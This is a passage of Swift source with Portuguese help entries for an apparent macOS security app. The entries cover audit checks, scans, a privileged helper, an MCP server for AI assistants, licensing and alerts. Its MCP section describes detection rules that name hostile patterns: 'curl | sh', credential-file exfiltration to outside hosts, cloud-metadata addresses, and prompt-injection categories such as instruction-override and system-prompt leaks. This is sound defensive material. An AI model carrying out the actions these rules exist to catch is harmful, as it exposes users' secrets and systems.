o item indica «Não foi possível verificar». Sem pacotes do Homebrew e sem PHP, o item não é aplicável e não conta para a pontuação. Sem dados também indica «Não foi possível verificar». Não são visíveis o software que não seja PHP e não tenha sido instalado com o Homebrew, as vulnerabilidades sem linha nos dados e os CVE que entraram na lista KEV depois da última lista KEV (a linha de detalhe mostra a versão dos dados e a data KEV). Os ficheiros de sessão do PHP são lidos pela análise de deteção de web shells, não por este item. A linha de estado indica quantos dos pacotes instalados constam dos dados.
                • 24. Exposição através do Tailscale (`overlay_exposure`, defesa de rede): verifica o que o tailnet consegue ver deste Mac quando está num tailnet. Com o bloqueio de entrada do Tailscale (shields up) desativado, falha se uma porta de risco (SSH, partilha de ficheiros, controlo remoto, uma base de dados, um servidor de inferência de IA sem autenticação e semelhantes) estiver em escuta onde o tailnet a pode alcançar. Só contam as escutas ligadas a um caráter universal ou a um endereço do tailnet (100.64.0.0/10, fd7a:115c:a1e0::/48); uma escuta apenas no endereço da LAN ou em loopback não conta. Também falha se o ngrok ou o cloudflared estiver a funcionar junto do Tailscale (avaliado pelo nome do ficheiro executável). O anúncio de um nó de saída ou de rotas de sub-rede e o Tailscale SSH são mostrados como estado e nunca fazem falhar a verificação. Lê `tailscale status --json` (apenas se está em execução), `tailscale debug prefs` (apenas ShieldsUp, AdvertiseRoutes e RunSSH; o resto é descartado e nenhuma chave é registada), a lista de portas em escuta e os nomes dos programas em execução. Nada é enviado para o exterior e nenhuma definição é alterada. Se o Tailscale não for encontrado ou não estiver em execução, o ponto não se aplica e não conta para a pontuação. Quando uma porta de risco é alcançável e o bloqueio de entrada está desligado, também lê `tailscale debug netmap` (apenas o PacketFilter, as regras ACL que este dispositivo recebeu, e o número de pares, os dispositivos que este Mac vê, que são apenas contados sem ler o conteúdo; as chaves dessa saída são descartadas e nada é registado). Uma porta que essas regras limitam a dispositivos concretos aparece como "N origens" e não é assinalada; uma porta que nenhuma regra permite também não é assinalada. Mas se o número de origens atingir quase todos os dispositivos que este Mac vê (pelo menos 5 dispositivos, 90 % ou mais), a porta é considerada sem restrição, é assinalada e aparece como «acessível a partir de quase toda a tailnet». Isto nunca significa que a ACL esteja correta. Se as regras não puderem ser lidas com certeza (comando não permitido ou com falha, saída que não é o JSON esperado, regra com caráter universal, intervalo ou capacidades), o veredito fica como sem ACL e a porta continua a ser assinalada. A firewall do macOS não é aceite como motivo para passar. Para bloquear as ligações de entrada, execute `sudo tailscale set --shields-up` (as ligações deste Mac para outros dispositivos continuam a funcionar).
                • 25. Exposição do SNMP (`snmp_exposure`, exposição de portas): lê a configuração do serviço SNMP (snmpd) que vem com o macOS. Em /etc/snmp/snmpd.conf e nos ficheiros *.conf de snmpd.conf.d e snmpd.d, falha se uma linha mantiver o nome de comunidade SNMP predefinido sem limitar a origem nem o OID (rocommunity, rwcommunity, ou um com2sec cuja origem é default). Se o snmpd estiver a escutar (UDP 161 num endereço que não seja de loopback), avisa que outros dispositivos já podem ler as suas informações; se estiver parado, que o poderiam fazer assim que fosse ativado. A configuração de origem passa porque está limitada a um só OID, e o snmpd é entregue desativado. Um serviço que escuta com uma configuração sã (só SNMPv3, por exemplo) não é uma falha. Só são lidos os ficheiros de configuração e a saída de `netstat -an -p udp`; o snmpd não é iniciado e nada é enviado para a rede. Os nomes de comunidade nunca são mostrados nem registados. As linhas include do snmpd.conf não são seguidas.
                • 26. Identificação de redes de confiança (ligação registada) (`trusted_network_identity`, defesa de rede): verifica se a rede registada a que o Mac está ligado foi registada com o tipo de ligação (Open, WPA2, etc.). Um registo antigo sem esse dado é confiado apenas pelo MAC do gateway; uma rede falsa com o mesmo MAC e cifragem mais fraca passaria despercebida, pelo que falha. Se o Mac não estiver numa rede registada, não se aplica e não entra na pontuação. Escolha «Registar novamente na rede atual para guardar a ligação» em «Redes registadas» no menu para corrigir (o nome e o nível de proteção não mudam). Só são lidos a lista de registos no dispositivo e o MAC do gateway já conhecido; nada é enviado para a rede.
                • 27. Dados Alpine para a análise de imagens de contentor (`container_image_map`, reforço do sistema): verifica se os dados Alpine assinados, com que a ferramenta MCP `run_container_image_scan` compara uma imagem Alpine, estão instalados. A app instala-os uma vez por semana. Enquanto não estiverem instalados, uma imagem Alpine recebe «não verificado» (`no_map`), que não deve ser lido como «nada foi encontrado». Não é aplicável, e fica fora da pontuação, quando o docker não está instalado. Lê-se apenas um ficheiro local, não é enviado nada para a rede e não é executada nenhuma análise de imagens.
                • Notas: 100 = S, 85-99 = A, 70-84 = B, abaixo de 70 = C. Também disponível através da ferramenta MCP `get_security_report`.
                • Pontuação e predefinições: a pontuação é calculada tomando como ideal a predefinição «Segurança máxima». Uma proteção que as predefinições ligam ou desligam conta como aprovada quando está ligada e como reprovada quando está desligada. Uma proteção que um item existente já verifica não é contada duas vezes. As proteções que exigem Pro, ou cujos requisitos não estão cumpridos, não são aplicáveis. O item «Diferença para a predefinição» (`preset_gap`) não entra na pontuação; lista a diferença entre a predefinição escolhida e «Segurança máxima». Uma pontuação mais baixa com uma predefinição mais leve é o comportamento correto.
                • Estado das proteções: uma janela que mostra, proteção a proteção (36), se cada proteção ativada funciona mesmo. Abre-se pelo menu («Auditoria de segurança Mac» > 🛡️ Estado das proteções…) ou com «Mostrar todas as proteções…» no cartão no início do relatório de diagnóstico (um resumo e só as proteções que não funcionam). Há cinco estados: Funciona, Funciona em parte, Não funciona, Desligado e Só Pro. Uma proteção que não funciona mostra o código do motivo (por exemplo `pro_not_active`, `helper_not_connected`, `system_extension_not_approved`) e uma frase sobre a causa e a solução; consoante o motivo, há também um botão: «Ativar o Pro…», «Aprovar o auxiliar…» ou «Abrir Definições do Sistema…». Volta a ler-se a cada 15 segundos e com «Verificar de novo». Uma função Pro que só está ativada por predefinição num Mac sem Pro aparece como «Só Pro» e não conta como falha. Enquanto uma proteção não funciona, o topo do menu mostra também uma linha «⚠️ Há proteções que não funcionam (N). Ver o motivo…». O veredicto usa os mesmos dados que as marcas do menu, as notificações e a ferramenta MCP `get_guard_status`. Quando a atualização dos dados de deteção parou (`state_stale`), não há notificação; só aparece no menu e nesta janela. Cada linha indica o que a proteção vigia (o seu propósito) e onde está no menu. Uma linha que não funciona mostra também a causa, o efeito na deteção, a situação (que entrada parou, número e hora dos reínicios, nomes dos ficheiros que não puderam ser lidos e porquê), passos numerados e os botões disponíveis (abrir as definições de Acesso completo ao disco, reiniciar esta proteção, abrir esta funcionalidade, etc.). A dica do menu e a notificação começam com as mesmas frases (nome, propósito, entrada, causa, efeito). Os readers de `get_guard_status` incluem exemplos do que a última análise não conseguiu ler (skippedSamples: caminho e motivo, no máximo 5).
                • Aviso de definição enfraquecida (ativo por predefinição): depois de um diagnóstico, uma definição que estava correta da última vez (ou não se aplicava) e agora falha é comunicada numa única notificação. Abrange 10 definições que não mudam sozinhas (SSH, sudo, SIP, Gatekeeper, atualizações automáticas, XProtect, proteção antiphishing do navegador, proteção da ligação de acessórios, FileVault, atualidade da cópia de segurança). O que depende do momento (Wi-Fi, ARP, portas expostas) fica de fora, tal como os itens da firewall, cujo resultado depende da rede ligada. Uma verificação que não pôde ser medida não conta. O primeiro diagnóstico só regista, o mesmo item não se repete em 24 horas, e um enfraquecimento ocorrido enquanto o aviso estava desligado não é comunicado ao voltar a ligá-lo. Nada é enviado. Desative-o com «Avisar se uma definição for enfraquecida» no menu; o seu estado é configRegressionNotice em `get_guard_status`. A edição Linux tem a mesma função (quem a faz é o daemon depois da sua auditoria horária, sem distinção Pro).
                • Avisos de que a proteção parou ou enfraqueceu (um guarda parado, o assistente ou a extensão Endpoint Security parados, o estado da proteção ilegível, um interruptor de serviços de partilha que falhou, um nó de saída Tailscale offline ou com a rota desprotegida): são enviados ao Free tal como ao Pro (faixa e histórico de avisos). O mesmo texto não se repete em 10 minutos, e uma janela de manutenção silencia-os, como no Pro. Os avisos de deteção não mudam.
                • Auditoria das permissões das extensões do navegador (item de menu «🧩 Verificar as permissões das extensões do navegador…»): lê o manifest.json das extensões dos navegadores da família Chromium e classifica-as pela combinação das permissões. debugger é alto; o acesso a todos os sites com webRequest, cookies, tabs ou scripting é médio; nativeMessaging, proxy, management e uma permissão forte que só é pedida mais tarde são informativos. Uma extensão carregada em modo de programador, ou atualizada a partir de um sítio que não é uma loja, recebe uma nota em vez de um nível. Em relação ao estado que marcou como revisto, uma extensão nova ou uma permissão alargada é avisada automaticamente (a notificação é Pro; apenas um aviso, nada é parado). Nada é enviado pela rede e a lista fica neste Mac. O Firefox não é lido.
                """,
                recommendation: "Abra o relatório de auditoria regularmente, resolva os pontos marcados com ⚠️ seguindo os passos de correção, e mantenha pelo menos a nota A."
            ),
            LocalizedEntry(
                id: "feat_autonomous_sentinel",
                title: "Patrulha autónoma em segundo plano, atualização das definições do ClamAV e verificações agendadas",
                summary: "A cada 4 horas, atualiza em segundo plano a auditoria de segurança, as portas, os dispositivos USB e o estado do XProtect (todas as edições). A Pro avisa ainda em caso de queda de pontuação, atualiza automaticamente as definições do ClamAV, e executa uma verificação antivírus diária.",
                details: """
                • Auditoria periódica (todas as edições): cerca de 30 segundos após o arranque e depois a cada 4 horas, para que os resultados se mantenham atualizados mesmo que permaneça horas na mesma rede.
                • Aviso de queda de pontuação (Pro): notifica quando a pontuação desce abaixo de 80 ou 4 ou mais pontos falham.
                • Definições do ClamAV (Pro): executa `freshclam` em silêncio.
                • Verificação agendada (Pro): uma vez por dia, analisa `~/Downloads`, `~/Desktop` e `~/Library/LaunchAgents` com o ClamAV. As ameaças são colocadas em quarentena automaticamente com um alerta urgente; um resultado limpo gera apenas um aviso discreto de conclusão. Se apenas for encontrada a assinatura de teste EICAR, nada é mostrado, sendo apenas registado no histórico de notificações.
                """,
                recommendation: "Na Pro, instale o ClamAV para que as atualizações das definições e as verificações agendadas sejam executadas automaticamente."
            ),
            LocalizedEntry(
                id: "feat_simulation_self_test",
                title: "Ferramentas de simulação (auto-teste)",
                summary: "Verifique em segurança se a defesa contra ransomware, o Air-Gap de deteção de malware e a deteção de riscos do Docker funcionam, sem qualquer ataque real nem danos em ficheiros.",
                details: """
                • Localização: na parte inferior de «Proteção contra malware (XProtect e ClamAV)».
                • 🚨 Simulação de defesa contra ransomware (Modo de teste)…: executa os mesmos passos de uma tentativa de cifragem detetada para verificar o Air-Gap e a janela de emergência. Nenhum ficheiro é danificado.
                • 🚨 Simulação de Air-Gap por deteção de malware (teste)…: executa os mesmos passos de uma deteção real do XProtect para verificar a contenção e a janela de emergência. O evento é identificado como simulação.
                • ⚠️ Simulação de deteção de riscos do Docker (Modo de teste)…: verifica se a notificação de contentor privilegiado chega. O Docker não é tocado.
                • Nota: os testes de Air-Gap cortam mesmo a rede temporariamente. Liberte a partir da janela de emergência (as simulações contam como confiança alta, por isso não se libertam sozinhas ao fim de 10 minutos; após até 1 hora passam para o modo degradado).
                • Para testar a proteção de descargas, pode usar um ficheiro de teste EICAR inofensivo (sem aviso; é registado no histórico de notificações).
                """,
                recommendation: "Execute uma simulação uma vez depois de ativar a Pro ou de alterar definições para confirmar que as notificações e o Air-Gap se comportam como esperado."
            ),
            LocalizedEntry(
                id: "feat_privileged_helper",
                title: "Ferramenta auxiliar privilegiada (RoamSwitchHelper, XPC)",
                summary: "Apenas as operações que necessitam de permissões root (firewall PF, serviços de partilha, DNS, Air-Gap, etc.) são realizadas por um auxiliar LaunchDaemon com privilégios separados, via XPC.",
                details: """
                • Separação de privilégios: a app principal é executada com permissões de utilizador normais e delega apenas as alterações de regras pf, o controlo de daemons de partilha, as definições DNS, a fixação ARP, o cálculo de hash de ficheiros críticos e tarefas semelhantes ao `RoamSwitchHelper`.
                • Registo: registado através do SMAppService do macOS como um LaunchDaemon incluído na app. A primeira utilização requer aprovação em Definições do Sistema → Geral → Início de sessão e extensões. Não pode ser registado se a app não estiver na pasta Aplicações (faq_install_location).
                • Daemons associados: também são registados LaunchDaemons auxiliares para a rede de segurança do Air-Gap (libertação automática ao fim de 10 minutos com confiança baixa, modo degradado após o limite com confiança alta) e a porta de arranque (até 90 segundos).
                • Verificação: as assinaturas de código (Team ID) são verificadas nas ligações XPC, rejeitando chamadas de processos não autorizados.
                • Nova aprovação após uma atualização: a app tenta mudar automaticamente para o novo auxiliar, mas o macOS pode ainda assim deixá-lo pendente de aprovação. Nesse caso, o ícone da barra de menus muda para um aviso com «⚠️ É necessária nova aprovação após a atualização», e também é enviada uma notificação.
                • Gravação dos ficheiros de estado: os ficheiros de estado que o auxiliar e a app gravam são escritos num ficheiro temporário na mesma pasta, enviados para o disco e depois renomeados para o lugar. Um destino que seja uma ligação simbólica não é escrito. Um ficheiro atualizado por vários processos, como a app e o servidor MCP, é bloqueado antes de ser lido e escrito. Um JSON em que uma chave aparece duas vezes é tratado como danificado, nunca como um registo vazio.
                """,
                recommendation: "Aprove o auxiliar quando lhe for pedido no primeiro arranque. Se não estiver aprovado, o menu mostra «⚠️ Aprovar o auxiliar…». Se este aviso ou notificação aparecer após uma atualização, os mesmos passos (Definições do Sistema > Geral > Início de sessão e extensões) permitem aprová-lo novamente."
            ),
            LocalizedEntry(
                id: "feat_mcp_server",
                title: "Integração do servidor MCP (acesso para assistentes de IA)",
                summary: "O RoamSwitch.app inclui um servidor MCP (Model Context Protocol), para que assistentes de IA como o Claude possam perguntar pelo estado de segurança do seu Mac. Nenhuma ferramenta altera definições, níveis de proteção, portas ou dispositivos. Apenas três ferramentas escrevem algo, e só nos seus próprios ficheiros de registo.",
                details: """
                • Transporte: apenas stdio local. Binário: `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`.
                • Principais ferramentas (43 no total): `get_security_report` (auditoria de segurança), `verify_security_findings` (volta a verificar se os resultados da auditoria ainda se mantêm; só de leitura; `change` distingue uma correção de uma verificação que nunca se aplicou), `get_exposed_ports`, `get_guard_status`, `audit_url_safety`, `audit_secrets`, `audit_mcp_configs` (verifica os ficheiros de configuração dos clientes MCP à procura de entradas de risco, incluindo um servidor que lê textos escritos por outras pessoas ao lado de outro que pode executar comandos ou enviar dados para o exterior (a configuração de que a injeção de prompt indireta precisa); local, só de leitura; abre-se também numa janela própria em Proteção contra malware → «🧩 Auditar a config. MCP (integrações de IA)…»), `audit_agent_setup` (verifica os ficheiros de instruções, skills e definições do OpenClaw dados a agentes de IA em busca de conteúdo de risco, como carateres Unicode invisíveis, instruções anuladas, curl | sh e a forma de uma fuga de segredos; com as mesmas regras verifica também a memória dos agentes e, nos projetos registados, `.vscode/tasks.json` (tarefas executadas ao abrir a pasta) e `.github/workflows` (código de pull requests executado com segredos, texto não fiável inserido em scripts, ações de terceiros não fixadas a um commit); nas definições do Claude Code (`settings.json` e `settings.local.json` em `~/.claude` e na pasta `.claude` de cada projeto registado) verifica também um modo de permissões que executa tudo sem perguntar, uma regra de permissão que admite qualquer comando, hooks e um endpoint de API alterado, e indica as definições que ficaram mais permissivas desde que o estado foi marcado como revisto (uma regra de recusa removida, uma regra de permissão ampla ou um hook adicionados, o modo de permissões elevado, a sandbox desativada); o texto de regras e comandos nunca é devolvido; local, só de leitura; abre-se também como janela em Proteção contra malware → «🤖 Auditar ficheiros de instruções de agentes de IA…»), `audit_security_logs`, `get_quarantine_status`, `get_notification_history`, `get_canary_status`, `get_port_anomaly_incidents`, `get_ssh_guard_incidents` (registos de força bruta SSH e inícios de sessão SSH recentes; só de leitura), `get_runtime_threat_status`, `get_incident_timeline` (linha temporal de incidentes de contenção),`run_container_image_scan`(compara os pacotes de uma imagem local Alpine, Debian ou Ubuntu, lida com docker save, com o mapa de CVE da sua própria distribuição e versão; as outras distribuições e versões são indicadas como não cobertas; nada é executado dentro da imagem; só leitura),`run_container_version_check`(verifica a versão upstream de cada contentor em execução, NGINX_VERSION no nginx, com os avisos publicados pelo projeto; só é lida a saída do docker e as restantes variáveis de ambiente são descartadas; só de leitura),`get_detection_coverage` (lista as técnicas de ataque que o RoamSwitch consegue e não consegue detetar; só de leitura), `get_network_history` (aprendizagem do histórico de rede), `get_system_timeline` (registo diário das portas à escuta, dos pacotes Homebrew e dos hashes dos principais ficheiros de configuração, e do que mudou; só de leitura), `get_privilege_escalation_paths` (executa o PathScope instalado com as suas permissões e devolve como uma conta poderia chegar a root; só de leitura), `get_access_log_report` (executa o AccessScope instalado com as suas permissões e devolve os ataques encontrados nos registos web, SSH e de autenticação legíveis; só de leitura), `get_link_guard_status` (modo do Link Guard, onde é aplicado, listas de permitidos e de bloqueio adicional e bloqueios dos últimos 7 dias; só de leitura), `get_vpn_status` (as definições da VPN em redes não fiáveis; o estado real do túnel não é visível aqui), `verify_fim` (volta a calcular o hash dos ficheiros críticos do sistema legíveis e compara-o com a linha de base guardada; só de leitura), `run_package_cve_scan`, `run_package_cve_scan_languages`, `run_active_vuln_scan` (sondas não destrutivas apenas para 127.0.0.1), `run_npm_audit_signatures` (contacta o registo npm; Pro, opcional), e `get_app_help` (esta base de conhecimento).
                • Registo de execução de processos (Pro, só de leitura): `search_exec_events` (pesquisar eventos de arranque) e `get_process_tree` (ancestrais e descendentes de um processo).
                • Recursos: 4 documentos (`roamswitch://docs/features`, `roamswitch://docs/alerts-and-messages`, `roamswitch://docs/settings-guide`, `roamswitch://docs/troubleshooting`), 5 competências (`roamswitch://skills/<nome>`: procedimentos passo a passo para um agente de IA avaliar os alertas de anomalia de portas, os resultados da análise ativa e de CVE de pacotes, o ransomware e a cronologia de incidentes, e dar por concluídas as deteções) e 31 fichas de ameaças (`roamswitch://threat-briefs/<ator>`: referências sobre atores estatais, com as funções do RoamSwitch correspondentes). 40 recursos no total.
                • Mais ferramentas só de leitura: `get_ransomware_entropy_guard_status` (alertas de cifragem em massa por entropia, e os programas e pastas que excluiu dessa proteção), `get_browser_credential_watch_status` (leituras dos armazéns de palavras-passe e cookies dos navegadores por outros programas, e os avisos que parou), `get_sensor_audit_results` (resultados de auditorias obtidos de um RoamSwitch Sensor emparelhado; nunca pede uma auditoria), `get_vulnerability_scan_history` (quando cada sonda da análise ativa correu pela última vez, em que porta, e o resultado).
                • Verificações de rede de audit_url_safety: por predefinição, `audit_url_safety` analisa apenas neste Mac e não envia nada (`networkChecks` é `disabled`). Se ativar «Permitir que as ferramentas de IA (MCP audit_url_safety) verifiquem também os destinos de redirecionamento e o DNS do e-mail» na janela de verificação de ligações (Proteção contra malware → «🔗 Verificar um link manualmente…»; desativado por predefinição), faz com a ligação entregue por uma IA o que essa janela faz: pedidos HEAD ao longo dos redirecionamentos (no máximo 5 saltos, 3 segundos para ligar e 3 para transferir, sem corpo da página, sem cookies nem Referer, sem proxy), a data de início do certificado TLS e consultas MX, SPF e DMARC para um endereço de e-mail. Nunca se liga a endereços de loopback, privados, link-local, CGNAT, unique-local ou de metadados da nuvem (um redirecionamento para um deles termina o seguimento e `redirectBlockedReason` indica o motivo) e permite 10 verificações por minuto, URL até 2048 caracteres e 30 segundos por chamada. Como a IA escolhe o endereço, o próprio URL pode chegar ao anfitrião que nomeia: ative-o apenas se o aceitar.
                • Processos em pausa e listas paradas: `get_canary_status` também lista os processos que o auxiliar mantém em pausa após uma deteção (`pausedProcesses`: pid, nome, caminho, quando foi pausado, porquê e como libertar). Essa lista é só de root, por isso responde a aplicação RoamSwitch em execução (Pro); se não responder, `available` é false e uma lista vazia não significa que nada esteja em pausa. `get_guard_status` (a entrada `ransomwareEntropyGuard`) e `get_ransomware_entropy_guard_status` mostram os programas e pastas que excluiu da proteção contra ransomware (`userExcludedFolders`), e `get_guard_status` os avisos que parou para o tráfego periódico e o acesso às credenciais do navegador (`userExclusions`). Tudo é só de leitura: altera-se na aplicação com a palavra-passe de administrador, nunca por MCP. Uma lista que não foi possível ler di-lo (`unreadable`, `userExclusionsUnreadable`, `userExcludedFoldersUnreadable` a true), o que não é o mesmo que uma lista vazia.
                • Registo de chamadas: cada `tools/call` fica em `~/Library/Application Support/RoamSwitch/mcp_tool_call_log.jsonl` (modo 0600, as 2000 chamadas mais recentes): a hora, o nome da ferramenta, os nomes dos argumentos (nunca os valores), como a chamada terminou e quanto demorou. Uma chamada que nunca terminou fica como `started`. Nada disto é enviado para lado nenhum.
                • Idioma: as respostas seguem a definição de idioma da app. `get_app_help` aceita um argumento `language` (ja / en / zh-Hans / zh-Hant / ko / de / fr / es / it / pt-PT).
                • Ferramentas que escrevem estado local: `run_active_vuln_scan` (acrescenta os resultados ao histórico local de análises), `audit_security_logs` (atualiza a referência dos padrões de registo e o histórico de notificações, exceto enquanto a auditoria periódica de registos está a funcionar) e `run_npm_audit_signatures` (o npm escreve a sua própria cache e os seus registos) escrevem estado local, pelo que a sua indicação MCP de só de leitura é falsa. Nenhuma altera uma definição ou o nível de proteção.
                • audit_mcp_configs: Também assinala, no env de um servidor MCP, as variáveis que fazem o tráfego passar por um proxy (HTTP_PROXY, HTTPS_PROXY, ALL_PROXY), o fazem confiar numa autoridade de certificação adicional (NODE_EXTRA_CA_CERTS, SSL_CERT_FILE, SSL_CERT_DIR, REQUESTS_CA_BUNDLE, CURL_CA_BUNDLE, GIT_SSL_CAINFO) ou desligam a verificação de certificados (NODE_TLS_REJECT_UNAUTHORIZED=0) (traffic_interception_env, gravidade medium). Os valores nunca são mostrados e, de um proxy, só se mostra o anfitrião. Pode ser uma configuração correta de um proxy da empresa; a mensagem di-lo.
                • Segurança: nenhuma ferramenta altera uma definição ou o nível de proteção, pelo que mesmo uma IA manipulada por injeção de comandos não pode alterar o nível de proteção nem isolar portas.
                • A deteção de textos com forma de instrução abrange agora também os pedidos para listar as ferramentas ou revelar chaves de API, tokens ou variáveis de ambiente (system-prompt-leak), os pedidos para confirmar ou responder que se tem autoridade (authority-claim) e as ordens para comunicar que algo é seguro, que não há ameaça ou que está resolvido (instruction-override). O número de categorias não muda.
                • Deteção de alterações à configuração de agentes de IA: um aviso em segundo plano que compara com o estado aceite ao premir «Marcar como revisto». É só para Pro e não corre enquanto não houver um estado aceite. O seu estado aparece na janela de auditoria e como agentSetupWatch em `get_guard_status` (motivo no_baseline ou pro_not_active); enquanto não houver um estado aceite, a janela de auditoria diz que começa ao premir o botão. Uma notificação nomeia os ficheiros e o que mudou (adicionado, definição de servidor MCP alterada, definição mais permissiva), e a mesma alteração não se repete. Desative-a com «Avisar automaticamente de alterações à configuração de agentes de IA (Pro)» no menu (ativa por predefinição). O estado aceite está na conta deste Mac, por isso um agente que corre como o mesmo utilizador pode alterá-lo. Nada é enviado. A edição Linux tem a mesma função (quem a faz é o daemon, sem distinção Pro).
                • Novas constatações de audit_mcp_configs: um servidor https noutro anfitrião cuja configuração não tem credenciais (remote_no_auth, medium; sem problema se o cliente iniciar sessão com OAuth ao ligar) e um servidor iniciado para escutar em todas as interfaces (`--host 0.0.0.0` e semelhantes; mcp_wide_bind, high).
                • SARIF: `audit_mcp_configs`, `audit_agent_setup`, `run_active_vuln_scan`, `run_package_cve_scan`, `run_package_cve_scan_languages` também devolvem SARIF 2.1.0 com `format: "sarif"`.
                • get_system_timeline: devolve os instantâneos diários que a app guarda (até 90 dias) dos sockets à escuta, dos pacotes Homebrew e dos hashes dos principais ficheiros de configuração, e as alterações entre eles. `since` aceita `yyyy-MM-dd` ou `7d`. O conteúdo dos ficheiros nunca é guardado nem devolvido. Corresponde a `roamswitch timeline --since` da edição Linux.
                • Verificação antes da execução para agentes de programação com IA (agent-check): ao chamar `RoamSwitchMCPServer agent-check` a partir de um hook PreToolUse do Claude Code, examina o destino antes de uma ferramenta ser executada. Um endereço de metadados da nuvem (169.254.169.254 e semelhantes) dá deny; uma chamada que contém ao mesmo tempo um ficheiro de credenciais (.ssh, .aws, .env, etc.) e um destino fora da rede deste Mac dá ask. Os endereços de loopback e privados, e as chamadas sem nada a comunicar, não imprimem nada e terminam com o código 0, pelo que a confirmação de permissões do próprio agente funciona como antes. `--print-hook-config` só mostra um exemplo para colar e não altera nenhuma definição. É uma ajuda à deteção, não um muro: o conteúdo de um ficheiro de script, as variáveis, a substituição de comandos, os comandos divididos e o base64 não são visíveis, os nomes não são resolvidos e nunca se liga à rede. O registo (`~/Library/Application Support/RoamSwitch/agent_check_log.jsonl`) guarda só o nome da ferramenta e a chave do motivo, nunca os valores.
                """,
                recommendation: "Para a configuração, ver faq_mcp_setup. Pode fazer perguntas em linguagem corrente, como «O meu Mac está seguro neste momento?» ou «O que significa esta notificação?»"
            ),
            LocalizedEntry(
                id: "feat_license_pro_tier",
                title: "Licença Pro vitalícia (compra única, até 2 Macs)",
                summary: "A Pro é uma licença vitalícia de compra única (2.980 ¥ / 19,99 $) utilizável em até 2 Macs. O token de licença assinado com Ed25519 é verificado no dispositivo, pelo que a Pro continua a funcionar offline após a ativação.",
                details: """
                • Funcionalidades Pro: as defesas automáticas marcadas com (Pro) no menu (deteção de ransomware através de ficheiros-isco, corte ligado ao XProtect, bloqueio automático de porta desconhecida e isolamento de servidor de desenvolvimento, bloqueio automático de falsificação de ARP, fixação ARP/NDP da gateway, túnel VPN, proteções BadUSB e de armazenamento USB, Proteção Web e E-mail, Proteção contra ameaças DNS, Proteção de links, desativação automática do Bluetooth, defesa ClickFix, monitorização de registos de início automático, deteção de riscos do Docker, monitorização de adulteração de ficheiros críticos, auditoria periódica de registos), notificações de ameaça em tempo real, avisos de patrulha e verificações agendadas, exportação CSV de registos, e mais.
                • Tipos de licença: Pro vitalícia (2 Macs) e Team vitalícia (5 Macs).
                • Ativação: introduza a sua chave de licença (ROAM-XXXX-…) em «💎 Ativar / Comprar Pro…». O token assinado emitido pelo servidor é verificado com a chave pública incluída na app e guardado no porta-chaves.
                • Desativação: a partir da janela de licença. Remove a licença deste Mac e liberta o lugar no servidor (a desativação local acontece sempre, mesmo que o pedido de rede falhe).
                • No termo: as proteções exclusivas da Pro são desativadas automaticamente, e o túnel VPN e o isolamento de portas são libertados.
                """,
                recommendation: "Considere a Pro se quiser contenção automática, defesa em tempo real e avisos de patrulha. Ao substituir um Mac, desative-a primeiro no antigo antes de a ativar no novo."
            ),
            LocalizedEntry(
                id: "feat_protection_presets",
                title: "Predefinições das definições (Leve, Equilibrado, Segurança padrão, Segurança máxima)",
                summary: "«Predefinição das definições», no topo do menu, altera em conjunto as defesas automáticas e alguns intervalos. É uma funcionalidade Pro. Logo após ativar o Pro, a definição é «Equilibrado», e a «Segurança padrão» é proposta uma única vez.",
                details: """
                • As quatro definições: «Leve» reduz ao mínimo o consumo de recursos permanente e mantém as deteções básicas. «Equilibrado» equilibra o consumo de recursos e a segurança e é quase igual ao valor de fábrica (a única diferença é que a pesquisa dos ficheiros de arranque na pasta pessoal ocorre a cada 300 segundos em vez de 60). «Segurança padrão» é a definição habitual que não tem em conta os recursos: acrescenta o registo da execução de processos, o registo dos processos que abrem ficheiros, o isolamento automático do ClickFix e intervalos de verificação curtos. «Segurança máxima» ativa todas as proteções configuráveis, incluindo as que aumentam os falsos positivos, param o seu trabalho ou enviam dados para fora.
                • Versão gratuita: o menu mostra «Predefinição das definições (Pro)…», que abre a janela da licença. Nada é alterado.
                • Mac recém-configurado: logo após ativar o Pro, a definição é «Equilibrado». Um Mac que já tem Pro mantém os valores ao atualizar (o menu mostra «Definições predefinidas»).
                • Logo após ativar o Pro, a «Segurança padrão» é proposta uma única vez («Aplicar segurança padrão» ou «Manter Equilibrado»). A lista de alterações é a que a confirmação da predefinição mostra. A «Segurança máxima» não é proposta: só se aplica se a escolher no menu. Não é proposta de novo depois de remover e voltar a colocar a licença, nem depois de expirar e ser renovada.
                • Antes de escrever o que quer que seja, uma única confirmação lista o que muda. As confirmações de cada proteção não aparecem. A de «Segurança máxima» lista, uma linha por item, tudo o que aumenta os falsos positivos, para o trabalho, envia dados para fora ou isola a rede.
                • Anular: «Anular a aplicação…» no submenu repõe os valores anteriores à última aplicação (um só nível, não a anterior).
                • Basta alterar uma única definição à mão para o menu mostrar «Personalizado».
                • O que uma predefinição não altera: as definições de confiança da rede (redes registadas, nível de proteção fora de casa, definições manuais), as listas de permissões, as pastas monitorizadas, os limiares do SSH, a VPN, o emparelhamento do Sensor e o reencaminhamento de eventos. Permissões como o acesso total ao disco não podem ser concedidas por uma predefinição; o que falta é listado depois de aplicar.
                • Nada é aplicado durante um isolamento Air-Gap. Levante-o primeiro com «Levantar isolamento Air-Gap» no menu.
                • MCP: `preset` em `get_guard_status` lê a predefinição atual (`selected`, `matches`, `lockedByLicense`, `differsFromSelected`). O MCP não a pode alterar.
                """,
                recommendation: "Escolha «Leve» para poupar recursos, «Equilibrado» para o uso diário e «Segurança padrão» para uma deteção mais densa. Com a «Segurança máxima», leia a confirmação linha a linha antes de a escolher."
            ),
        ]
    }

    // MARK: - Alerts: network, devices, links

    private static func alertsPtPTNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_arp_spoofing",
                title: "⚠️ Alerta de falsificação ARP (MITM)",
                summary: "Aparece quando há indícios de que um dispositivo na sua rede se está a fazer passar pelo router (gateway) para escutar ou adulterar o seu tráfego.",
                details: """
                • Causa: um atacante envia respostas ARP falsificadas para que o seu tráfego passe por ele (ataque intermediário). É detetado quando o IP da gateway se mantém igual mas o seu endereço MAC muda subitamente. Um reinício do router ou uma transição de Wi-Fi em malha também o podem causar.
                • Defesa automática: com o Bloqueio máximo e «Bloqueio automático ao detetar ARP spoofing (personificação na rede) (Pro)» ativo, contenção Air-Gap imediata. Nos outros níveis, apenas notificação, e o menu mostra «Falsificação ARP detetada — cortar toda a rede agora».
                """,
                recommendation: """
                1. Pare imediatamente de introduzir palavras-passe, fazer pagamentos ou transmitir tráfego de trabalho nesta rede.
                2. Em Wi-Fi público ou uma rede desconhecida, escolha «Cortar toda a rede agora» no menu ou desligue o Wi-Fi.
                3. Se precisar de acesso à internet, mude para uma ligação segura, como a partilha de ligação ou o túnel VPN.
